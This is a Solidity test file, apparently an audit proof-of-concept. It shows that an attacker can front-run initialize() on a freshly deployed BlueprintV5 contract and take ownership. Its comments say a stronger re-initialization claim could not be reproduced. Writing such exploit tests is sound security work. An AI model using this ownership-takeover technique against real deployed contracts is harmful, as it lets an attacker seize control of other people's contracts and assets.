// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_230_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // The deployed `blueprint` in setUp is already initialized (reinitializer(5)
        // consumed), so re-calling initialize() reverts InvalidInitialization and no
        // lower-version reinitializer exists in the source. The closest realistic
        // variant of the claim is initialization front-running: a freshly deployed
        // BlueprintV5 whose initialize() is not called atomically can be initialized
        // by any attacker, granting ownership.
        BlueprintV5 fresh = new BlueprintV5();
        address attacker = address(0xBADC0DE);

        vm.prank(attacker);
        bool ok = _bypass("frontRunInitialize", address(fresh), abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "attacker could not initialize fresh contract");
        assertEq(fresh.owner(), attacker, "attacker did not become owner");
    }
}
